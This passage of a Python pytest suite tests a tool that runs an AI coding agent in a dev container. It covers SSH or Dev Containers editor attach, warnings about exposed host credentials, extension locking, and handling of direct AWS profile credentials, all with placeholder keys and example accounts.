    def test_kiro_starts_the_container_itself_and_attaches_over_ssh(self, monkeypatch, quiet_host, layout,
                                                                    workspace, tmp_path, capsys):
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        calls, settings_seen = [], []
        key = tmp_path / "key"
        key.write_text("private")
        key.with_suffix(".pub").write_text("ssh-ed25519 AAAA cactus\n")
        monkeypatch.setattr(sshremote, "client_key", lambda base: key)
        monkeypatch.setattr(sshremote, "editor_has_extension", lambda editor: True)
        monkeypatch.setattr(sshremote, "start_container", lambda ws, config=None: calls.append(("up", ws, config))
                            or "c1")
        monkeypatch.setattr(sshremote, "prepare_editor_server",
                            lambda c, editor, extensions, settings: calls.append(("prepare", c, extensions))
                            or settings_seen.append(settings) or "ready")
        monkeypatch.setattr(sshremote, "ensure_ssh_config", lambda k: calls.append(("ssh", k)) or [])
        opened = []
        monkeypatch.setattr(session_module, "open_in_devcontainer",
                            lambda ws, editor, ws_hash: opened.append((editor.key, ws_hash)) or (True, "opened"))
        session = make_session(Config(ide="kiro", extensions=["hashicorp.terraform"]), workspace, layout,
                               launch_ide=True)
        session.start()
        try:
            # The agent asked for, and nothing else unasked: Kiro gets no Live Preview.
            # devcontainer.json stays on the host: the workspace gets no .devcontainer.
            written = session.session_dir / "devcontainer" / "devcontainer.json"
            assert calls == [("up", workspace, written),
                             ("prepare", "c1", ["anthropic.claude-code", "hashicorp.terraform"]), ("ssh", key)]
            assert session.container_id == "c1"  # what a remote instance runs the agent in (remotehost.py)
            assert not (workspace / ".devcontainer").exists()
            assert opened == [("kiro", session.ws_hash)]
            # What the Dev Containers extensions take from devcontainer.json, for the SSH remote.
            assert settings_seen[0]["git.terminalAuthentication"] is False
            assert settings_seen[0]["github.gitAuthentication"] is False
            assert settings_seen[0]["remote.autoForwardPorts"] is False
            assert settings_seen[0]["remote.portsAttributes"] == {"8420": {"onAutoForward": "ignore"}}
            assert (session.session_dir / "ssh" / "authorized_keys").read_text() == "ssh-ed25519 AAAA cactus\n"
            devcontainer = json.loads(written.read_text())
            assert f"--name=cactus-{session.ws_hash}" in devcontainer["runArgs"]
            assert not any("/.devcontainer," in m for m in devcontainer["mounts"])
            # Kiro's login, shared like an agent's: the mount point inside the read-only ~/.aws is there.
            assert (session.aws_dir / "sso" / "cache").is_dir()
            assert "Kiro login: none yet" in capsys.readouterr().out
            kiro = layout.workspace_dir(session.ws_hash) / "kiro-data" / "kiro-auth-token.json"
            kiro.write_text('{"accessToken": "a", "refreshToken": "r", "expiresAt": "2099-01-01T00:00:00Z"}')
            session._sync_login()
            assert (layout.base / "kiro-auth" / "kiro-auth-token.json").read_text() == kiro.read_text()
        finally:
            session.stop()
        assert not (session.aws_dir / "sso").exists()

    def test_kiro_container_failure_stops_the_start(self, monkeypatch, quiet_host, layout, workspace, tmp_path):
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        key = tmp_path / "key"
        key.write_text("private")
        key.with_suffix(".pub").write_text("ssh-ed25519 AAAA cactus\n")
        monkeypatch.setattr(sshremote, "client_key", lambda base: key)
        monkeypatch.setattr(sshremote, "editor_has_extension", lambda editor: None)

        def fail(ws, config=None):
            raise sshremote.SSHRemoteError("devcontainer up failed: no docker")
        monkeypatch.setattr(sshremote, "start_container", fail)
        session = make_session(Config(ide="kiro"), workspace, layout)
        with pytest.raises(SessionError, match="Kiro: devcontainer up failed"):
            session.start()
        session.stop()


    def test_vs_code_attaches_over_ssh_by_default_and_hears_nothing_of_bridges(self, monkeypatch, quiet_host,
                                                                                layout, workspace, capsys):
        from cactus import bridges, sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        prepared, looked = [], []
        monkeypatch.setattr(sshremote, "prepare_editor_server",
                            lambda c, editor, extensions, settings: prepared.append(editor.key) or "ready")
        monkeypatch.setattr(bridges, "exposure", lambda *a: looked.append(a) or bridges.Exposure())
        session = make_session(Config(), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert prepared == ["vscode"] and looked == []
            assert load_metadata(session.session_dir).attach == "ssh"
            assert "Dev Containers" not in capsys.readouterr().out
        finally:
            session.stop()

    def test_dev_containers_says_what_its_bridges_reach_before_the_editor_opens(self, monkeypatch, quiet_host,
                                                                                layout, workspace, capsys):
        from cactus import bridges, sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        order = []
        monkeypatch.setattr(sshremote, "start_container", lambda ws, config=None: order.append("ssh") or "c1")
        found = bridges.Exposure(agent_keys=[("this computer", "ED25519 jane@laptop")],
                                 git=[("github.com", "jane", "")])
        monkeypatch.setattr(bridges, "exposure", lambda editor, ws, hosts: order.append(("look", editor.attach)) or found)
        monkeypatch.setattr(session_module, "open_in_devcontainer",
                            lambda ws, editor, ws_hash: order.append(("open", editor.attach)) or (True, "opened"))
        session = make_session(Config(attach="dev-container"), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert order == [("look", "dev-container"), ("open", "dev-container")]  # no SSH container either
            out = capsys.readouterr().out
            assert "ED25519 jane@laptop" in out and "git credential for github.com (jane)" in out
            notes = [json.loads(line) for line in layout.notifications.read_text().splitlines()]
            note = [n for n in notes if n["kind"] == "editor"][0]
            assert note["severity"] == "medium" and "Dev Containers" in note["title"]
            assert note["reasons"] == ["SSH agent (this computer): 1 key", "Git credentials: github.com"]
            assert "jane" not in json.dumps(note)  # a notification may leave the computer
            assert load_metadata(session.session_dir).attach == "dev-container"
            devcontainer = json.loads((workspace / ".devcontainer" / "devcontainer.json").read_text())
            assert not any(a.startswith("--name=") for a in devcontainer["runArgs"])
            assert any(m.endswith("/.devcontainer,type=bind,readonly") for m in devcontainer["mounts"])
            assert not (session.session_dir / "devcontainer").exists()
        finally:
            session.stop()

    def test_no_ide_starts_the_container_with_the_agents_cli_alone(self, monkeypatch, quiet_host, layout, workspace):
        """--ide none: the container and the agent's CLI; nothing of the editor's, even with it on this machine."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        started = []
        monkeypatch.setattr(sshremote, "start_container", lambda ws, config=None: started.append(ws) or "c1")
        monkeypatch.setattr(session_module, "editor_version", lambda editor: ("1.99.0", "abc123"))
        monkeypatch.setattr(sshremote, "prepare_editor_server", lambda *a: pytest.fail("no editor server"))
        monkeypatch.setattr(sshremote, "ensure_editor_image", lambda *a: pytest.fail("no editor image"))
        monkeypatch.setattr(sshremote, "editor_has_extension", lambda editor: pytest.fail("no editor to ask"))
        session = make_session(Config(), workspace, layout, launch_ide=False)
        session.start()
        try:
            assert started == [workspace] and session.config.agent_cli is True
            assert json.loads(session._devcontainer_file().read_text())["image"] == "cactus-devcontainer-cli"
        finally:
            session.stop()

    def test_the_container_starts_from_the_editors_image(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """Its server and the session's extensions installed once (sshremote.ensure_editor_image)."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        asked = []
        monkeypatch.setattr(sshremote, "ensure_editor_image", lambda tools, editor, extensions:
                            asked.append((tools, editor.key, extensions)) or ("cactus-devcontainer-vscode", "built"))
        session = make_session(Config(extensions=["hashicorp.terraform"]), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert asked == [("cactus-devcontainer", "vscode",
                              ["anthropic.claude-code", "ms-vscode.live-server", "hashicorp.terraform"])]
            devcontainer = json.loads(session._devcontainer_file().read_text())
            assert devcontainer["image"] == "cactus-devcontainer-vscode"
        finally:
            session.stop()

    @pytest.mark.parametrize("case", ["build failed", "dev-container", "no editor"])
    def test_otherwise_the_tools_image(self, monkeypatch, quiet_host, layout, workspace, case):
        """A failed build is a warning; Dev Containers installs its own server; no editor here, no image of it."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        if case == "build failed":
            monkeypatch.setattr(sshremote, "ensure_editor_image", lambda *a: (None, "Warning: no build"))
        else:
            monkeypatch.setattr(sshremote, "ensure_editor_image", lambda *a: pytest.fail("no editor image"))
        if case == "no editor":
            monkeypatch.setattr(session_module, "editor_version", lambda editor: (None, None))
        session = make_session(Config(attach="dev-container" if case == "dev-container" else None), workspace,
                               layout, launch_ide=case != "no editor")
        session.start()
        try:
            devcontainer = json.loads(session._devcontainer_file().read_text())
            # No editor: the agent runs from its CLI, baked into the image.
            assert devcontainer["image"] == ("cactus-devcontainer-cli" if case == "no editor" else "cactus-devcontainer")
        finally:
            session.stop()

    @pytest.mark.parametrize("locked", [True, False])
    def test_lock_installs_locks_the_servers_extensions(self, monkeypatch, quiet_host, layout, workspace, locked):
        """After cactus has installed the session's: nothing in the session adds or updates one."""
        from cactus import sshremote
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        order, settings_seen = [], []
        monkeypatch.setattr(sshremote, "prepare_editor_server", lambda c, editor, extensions, settings:
                            order.append("prepare") or settings_seen.append(settings) or "ready")
        monkeypatch.setattr(sshremote, "lock_extensions",
                            lambda container, editor: order.append(("lock", container, editor.key)) or "locked")
        session = make_session(Config(lock_installs=locked), workspace, layout, launch_ide=True)
        session.start()
        try:
            assert order == (["prepare", ("lock", "container-id", "vscode")] if locked else ["prepare"])
            assert ("extensions.autoUpdate" in settings_seen[0]) is locked
            if locked:
                assert settings_seen[0]["extensions.autoUpdate"] is False
        finally:
            session.stop()

    def test_with_no_editor_to_open_nothing_is_looked_at(self, monkeypatch, quiet_host, layout, workspace):
        """--ide none, and a remote session's instance: no editor opens, so no bridge is there to warn about."""
        from cactus import bridges
        sts, _ = stubbed_sts()
        use_sts(monkeypatch, sts)
        monkeypatch.setattr(bridges, "exposure", lambda *a: pytest.fail("looked at the host's credentials"))
        session = make_session(Config(attach="dev-container"), workspace, layout, launch_ide=False)
        session.start()
        session.stop()


def test_no_editor_attaches_the_ssh_way_unless_asked(tmp_path, layout):
    """A start with no editor (the Web UI, a schedule) on a dev-container config: cactus starts the container itself."""
    workspace = tmp_path / "ws"
    workspace.mkdir()
    config = Config(attach="dev-container")
    assert make_session(config, workspace, layout).editor.attach == "ssh"
    assert make_session(config, workspace, layout, launch_ide=True).editor.attach == "dev-container"
    asked = make_session(config, workspace, layout, options={"attach": "dev-container"})
    assert asked.editor.attach == "dev-container"  # --ide none,attach=dev-container: devcontainer up is the user's


def test_extra_context_reaches_the_agent(tmp_path, layout):
    """A remote session tells the agent where its replies go (remotehost.py), even with nothing else to say."""
    workspace = tmp_path / "ws"
    workspace.mkdir()
    session = make_session(Config._from_dict({"profiles": []}), workspace, layout)
    session.extra_context = ["", "## Your replies go to the user's phone"]
    session._write_managed()
    text = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
    assert text.startswith(f"# Session {session.session_id}") and "Your replies go to the user's phone" in text


def direct_credentials(access_key, minutes=60):
    """A direct profile's credentials as botocore resolves an SSO permission set: temporary, with an expiration."""
    from datetime import timedelta

    from botocore.credentials import RefreshableCredentials
    expiry = (datetime.now(timezone.utc) + timedelta(minutes=minutes)).isoformat()
    return RefreshableCredentials.create_from_metadata(
        {"access_key": access_key, "secret_key": "s" * 40, "token": "t" * 40, "expiry_time": expiry},
        refresh_using=lambda: None, method="sso")


class TestDirectCredentials:
    """A no_role profile with no role to assume (discouraged): its own credentials reach the container as they are."""

    CALLER = "arn:aws:sts::222222222222:assumed-role/AWSReservedSSO_Admin_abc/jane.doe"

    @pytest.fixture
    def aws_config(self, monkeypatch, tmp_path):
        path = tmp_path / "aws-config"
        path.write_text("[profile sso]\nsso_session = org\nsso_account_id = 111111111111\nsso_role_name = Admin\n"
                        "[profile switch]\nrole_arn = arn:aws:iam::222222222222:role/R\nsource_profile = sso\n")
        monkeypatch.setenv("AWS_CONFIG_FILE", str(path))

    def test_only_profiles_with_no_role_to_assume(self, aws_config, layout, workspace):
        """-n: a role_arn profile assumes its role, an SSO one hands over its credentials, a named role wins."""
        config = Config(profiles=["sso", "switch", "other"],
                        no_role=[OwnRole("other", "OrgRole", "sso"), OwnRole("s*")])
        session = make_session(config, workspace, layout)
        session._own_credentials(["sso", "switch", "other", "unlisted"])
        assert config.direct == ["sso"]
        assert not config.uses_profile_role("sso") and config.uses_profile_role("switch")

    @pytest.mark.parametrize("permissions, policy_files, message", [
        (["s*=readonly/n"], [], "-p s\\*=readonly/n cannot apply"),
        (["sso/n"], ["/tmp/p.json"], "--policy-file /tmp/p.json cannot apply"),
        (["sso/n@mgmt"], [], "name the role 'mgmt' assumes"),
    ])
    def test_what_cannot_apply_is_refused(self, aws_config, layout, workspace, permissions, policy_files, message):
        from cactus.config import permission_roles
        config = Config(profiles=["sso"], no_role=permission_roles(permissions)[1])
        session = make_session(config, workspace, layout,
                               options={"permissions": permissions, "policy_files": policy_files})
        with pytest.raises(SessionError, match=message):
            session._own_credentials(["sso"])

    def start(self, monkeypatch, layout, workspace, config, others=None):
        """Every new boto3 session on the direct profile resolves new credentials (a new GetRoleCredentials)."""
        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "222222222222", "Arn": self.CALLER, "UserId": "u"})
        stubber.activate()
        issued = []

        def clients(profile):
            if others and profile in others:
                return others[profile]
            issued.append(f"ASIADIRECT{len(issued):07d}")
            return {"sts": sts, "credentials": direct_credentials(issued[-1])}  # no iam: none may be called
        use_aws(monkeypatch, clients)
        session = make_session(config, workspace, layout)
        session.start()
        return session, stubber, issued

    def test_the_profile_credentials_as_they_are(self, monkeypatch, quiet_host, layout, workspace, capsys):
        session, stubber, issued = self.start(monkeypatch, layout, workspace,
                                              perm_config(profiles=["acme-dev"], direct=["acme-*"]))
        try:
            creds = json.loads((session.aws_dir / "acme-dev.json").read_text())
            assert creds["AccessKeyId"] == issued[-1] and creds["SessionToken"] == "t" * 40
            stubber.assert_no_pending_responses()  # no AssumeRole: the stub would have refused it
            state = session._states[0]
            assert state.direct and state.account_id == "222222222222" and state.policy.inline_document == ""
            out = capsys.readouterr().out
            assert "OWN CREDENTIALS (discouraged): acme-dev has no role to assume" in out
            assert "no permission requests" in out and "no revocation" in out
            assert f"{PERM_COMMAND}: disabled (direct credentials only" in out
            # No request channel and no managed instructions: nothing could be granted.
            assert session._channel is None and session.config.ask_access is False
            assert not (layout.context_dir(session.session_id) / CONTEXT_FILE).exists()
            meta = load_metadata(session.session_dir)
            assert meta.direct == ["acme-dev"] and meta.session_policies == {}
            assert meta.roles == {"acme-dev": self.CALLER} and meta.caller_arns == {"acme-dev": self.CALLER}
            assert meta.source_identities == {"acme-dev": None} and meta.access_keys == {"acme-dev": [issued[-1]]}
            assert session_module.permission_summary(meta) == ["acme-dev=direct"]
        finally:
            session.stop()
        assert "Cactus cannot revoke them; a copy stays valid until" in capsys.readouterr().out

    def test_renewed_from_the_profile(self, monkeypatch, quiet_host, layout, workspace):
        session, _, issued = self.start(monkeypatch, layout, workspace,
                                        Config(profiles=["acme-dev"], direct=["*"], debug_renewal_seconds=7200))
        try:
            first = issued[-1]
            assert session._renew_credentials() is not None
            assert issued[-1] != first
            assert json.loads((session.aws_dir / "acme-dev.json").read_text())["AccessKeyId"] == issued[-1]
            assert session.metadata.access_keys["acme-dev"] == [first, issued[-1]]
        finally:
            session.stop()

    def test_unchanged_credentials_are_not_a_renewal(self, monkeypatch, quiet_host, layout, workspace):
        session, _, _ = self.start(monkeypatch, layout, workspace,
                                   Config(profiles=["acme-dev"], direct=["*"], debug_renewal_seconds=7200))
        try:
            same = session._states[0].credentials
            monkeypatch.setattr(session_module, "profile_credentials", lambda _s: same)
            assert session._renew_credentials() is None
        finally:
            session.stop()

    def test_revoking_says_they_stay_valid(self, monkeypatch, quiet_host, layout, workspace):
        session, _, _ = self.start(monkeypatch, layout, workspace, Config(profiles=["acme-dev"], direct=["*"]))
        try:
            [warning] = session.revoke_credentials()
            assert "direct credentials cannot be revoked: a copy stays valid until" in warning
            assert not (session.aws_dir / "acme-dev.json").exists()
        finally:
            session.stop()

    def test_mcp_only_is_refused(self, monkeypatch, quiet_host, layout, workspace):
        """mcp_only is a deny in the session policy, which direct credentials do not have."""
        use_aws(monkeypatch, lambda p: pytest.fail("no AWS call before the refusal"))
        session = make_session(Config(profiles=["acme-dev"], direct=["*"], mcp_only=True), workspace, layout)
        try:
            with pytest.raises(SessionError, match="mcp_only works through the session policy, and acme-dev"):
                session.start()
        finally:
            session.stop()

    def test_long_term_keys_are_refused(self, monkeypatch, quiet_host, layout, workspace):
        from botocore.credentials import Credentials

        sts = boto3.client("sts", region_name="us-east-1")
        stubber = Stubber(sts)
        stubber.add_response("get_caller_identity", {"Account": "222222222222", "UserId": "u",
                                                     "Arn": "arn:aws:iam::222222222222:user/jane.doe"})
        stubber.activate()
        use_aws(monkeypatch, lambda p: {"sts": sts, "credentials": Credentials("AKIAEXAMPLE", "s" * 40)})
        session = make_session(Config(profiles=["legacy"], direct=["*"]), workspace, layout)
        try:
            with pytest.raises(SessionError, match="long-term"):
                session.start()
        finally:
            session.stop()

    def test_next_to_a_cactus_role_profile(self, monkeypatch, quiet_host, layout, workspace, capsys):
        """The other profile keeps its role, policy and requests; a request for the direct one is refused."""
        sts, stubber = stubbed_sts()
        session, _, _ = self.start(monkeypatch, layout, workspace,
                                   perm_config(profiles=["dev", "acme-dev"], direct=["acme-*"]),
                                   others={"dev": {"sts": sts}})
        try:
            assert [s.direct for s in session._states] == [False, True]
            assert json.loads((session.aws_dir / "dev.json").read_text())["AccessKeyId"] == "ASIAEXAMPLE000000"
            assert session._channel is not None
            text = (layout.context_dir(session.session_id) / CONTEXT_FILE).read_text()
            assert "| `acme-dev` | 222222222222 | the profile's own credentials | none | - |" in text
            assert "no permission request can be made for it" in text and '{"profile": "dev",' in text
            drop_request(session, "300", {**REQUEST, "profile": "acme-dev"})
            session.handle_requests(prompt_input=answers())
            response = read_response(session, "300")
            assert response["status"] != "approved" and "runs on its own credentials (direct)" in response["message"]
            meta = load_metadata(session.session_dir)
            assert list(meta.session_policies) == ["dev"] and meta.direct == ["acme-dev"]
            assert session_module.permission_summary(meta) == ["dev=ReadOnlyAccess", "acme-dev=direct"]
            stubber.assert_no_pending_responses()
        finally:
            session.stop()
